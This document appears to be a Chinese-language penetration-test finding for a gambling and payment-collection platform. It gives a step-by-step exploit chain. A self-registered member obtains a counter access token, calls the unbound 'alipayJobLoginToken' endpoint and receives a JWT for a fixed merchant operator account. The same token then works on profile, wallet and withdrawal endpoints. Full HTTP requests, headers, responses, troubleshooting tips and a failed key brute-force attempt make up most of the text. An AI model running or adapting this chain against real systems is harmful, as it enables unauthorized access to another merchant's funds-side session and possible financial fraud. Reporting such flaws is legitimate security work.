# 柜台 alipayJobLoginToken 无调用者绑定 → 固定商户作业账号 JWT（跨商户资金侧会话）

## 指纹 / 适用面
- Nuxt3 H5 + ASP.NET Core WebAPI 的博彩 / 代收代付平台：
  - 柜台（counter）站点路径 `/api/counter/front/merchant/*`，头族 `Merchant: <mchId>` / `MemberId` / `WalletMemberId`
  - 会员面 `GET /api/common/WalletCounter/JumpToPaymentList`
- 判定点：`POST /api/counter/front/merchant/alipayJobLoginToken` 存在，空请求体即回 `code:0` + `loginUrl`（含 HS256 JWT，header `kid=user-jwt-key`）。
- **同源判据（决定是否在授权范围内）**：loginUrl 宿主页 `window.__APP_CONFIG__.api.baseUrl` 指向的后端域名，DNS 解析结果与主站为同一批边缘 IP（本例 174.35.102.180）⇒ 同源站 IP。
  不能只凭 loginUrl 子域名字陌生就判成「弱关联第三方」而放弃。

## 前置
1. 一枚自造普通会员账号及其 member JWT。
2. 从会员面跳转接口现取柜台 accessToken（**只 unquote 一次**，双重解码恒回 6102）。
3. 三头族：`Merchant: <mchId>` / `MemberId: <memberId>` / `WalletMemberId: <walletMemberId>`，Origin/Referer = 柜台站点。
4. 无二次认证、无角色校验。

## 复现步骤

### 1) 取柜台 accessToken（任意会员）
```http
GET https://<api-host>/api/common/WalletCounter/JumpToPaymentList HTTP/1.1
Host: <api-host>
Authorization: Bearer <会员 member JWT>
x-ts: <毫秒>
x-nonce: <uuid>
x-signature: <按 kb#510 / kb#551 口径构造，guest key 即可>
Origin: https://<柜台站点>
```
200：
```json
{"isSuccess":true,"errorCode":10000,
 "data":"https://<counter-host>/counter/payment-account/type-all?mchId=<mchId>&sourceMemberId=<memberId>&accessToken=<...>"}
```
accessToken 单次 unquote 后约 312B。

### 2) 换作业账号 JWT（空请求体）
```http
POST https://<counter-host>/api/counter/front/merchant/alipayJobLoginToken HTTP/1.1
Host: <counter-host>
Authorization: Bearer <柜台 accessToken>
Merchant: <mchId>
MemberId: <memberId>
WalletMemberId: <walletMemberId>
Origin: https://<counter-host>
Referer: https://<counter-host>/
Content-Length: 0
```
→ 200 / ~785B：
```json
{"code":0,"msg":"操作成功","data":{"loginUrl":"https://<滚动子域>?token=<HS256 JWT>&open_task_windows=1"}}
```

### 3) 离线解码 JWT（不发包）
base64url 解 payload 段，得到固定五元组：
```
nameidentifier = <作业账号 id>
name           = <作业账号 username>
full_name      = <full_name>
merchant_code  = <商户码>
session_id     = <固定 session id>
nbf / exp      = 有效期约 2h10m
```
判据：五元组**与调用者零关联**，且跨数小时、多次独立签发逐字节相同（只有 nbf/exp 与 loginUrl 宿主子域滚动）⇒ 服务端在为固定作业账号无条件续签会话凭据。

### 4) 取落地后端地址
```http
GET https://<loginUrl 宿主>/ HTTP/1.1
```
200，页面内：
```js
window.__APP_CONFIG__ = {
  "api":{"baseUrl":"https://<user-api>","timeout":50000,"prefix":"/api"},
  "websocket":{"baseUrl":"wss://<ws-api>"},
  "captcha":{"scriptUrl":"/vendor/boc.js","captchaId":"..."}
}
```
把 `<user-api>` 与主站做 DNS 比对，同批边缘 IP 才算同源。

### 5) 令牌落地验证
```http
GET https://<user-api>/api/v1/user/me/profile HTTP/1.1
Authorization: Bearer <第 3 步的 JWT>
Origin: https://<loginUrl 宿主>
Referer: https://<loginUrl 宿主>/
```
→ 200：
```json
{"IsSuccess":true,"StatusCode":200,"ErrorCode":"SUCCESS",
 "Data":{"id":<nameidentifier>,"username":"<name>","hasSecondaryPassword":false,
         "hasBankCard":false,"balance":0,"availableBalance":0}}
```
继续（同一 Bearer）：
- `GET /api/v1/user/wallets/me` → `{"Data":{"balance":0,"currency":"CNY","depositGiftRate":0.5,"depositRatio":100,"withdrawEnabled":true}}`
- `GET /api/v1/user/withdraw/page-info` → 提现渠道汇率与限额（如 C币 100–70000；USDT exchangeRate 6.62 / 15–70000）
- `GET /api/v1/user/registration-links` → 200（空列表也算通过）

### 6) 阴性对照（必做，否则结论不可信）
- 同 profile 路径删掉 `Authorization`（其余不变）→ 连接被对端直接关闭（`Remote end closed connection without response`）。
- 打 `GET /api/v1/zzz_nonexistent_<随机>` → 同样被关闭 ⇒ 后端对无认证/未知路由直接断连。
- 柜台侧删掉 `Authorization` 只留三头 → 200 `{"code":6102,"msg":"通道访问超时，请重试"}` ⇒ 鉴权层真实存在。
- 柜台侧打 `GET /api/zzz_nonexistent_<随机>` → 200 `{"code":404,"msg":"无效URL"}` ⇒ 200 是真实路由放行，不是网关兜底。

## 影响与定级
- 任意自造会员（零归属、零角色）即可取得固定第三方代收作业账号的**已认证会话**：读个人信息、钱包（withdrawEnabled=true）、提现汇率/限额配置，并可继续访问该工作台其它业务接口（提现下单、代收订单推进）。
- high：跨商户资金侧账号的已认证读写通道；未调用 `/api/v1/user/withdraw/create` 等写面（会触发真实出款），故未升 critical。

## 失败常见原因
- accessToken 双重 unquote → 恒 `6102 通道访问超时`。
- 少 `Merchant` / `MemberId` / `WalletMemberId` 任一头 → 拒绝。
- Origin/Referer 与柜台站点不一致。
- loginUrl 宿主子域每次签发滚动，`__APP_CONFIG__` 必须现取，不能写死。
- 想用 HS256 密钥爆破伪造 claims：rockyou 14,344,390 词对 `kid=user-jwt-key` 全未命中，此路线已证否；只能走「服务端为我签发」。

## 证伪条件
a) 该 JWT 打 `<user-api>/api/v1/user/me/profile` 返回 401 / 签名不匹配 → 结论不成立；
b) 换另一个会员的 token 换出的 JWT 身份不同 → 属正常逐会员签发（现存证据相反：三次签发五元组恒定且不含调用者身份）。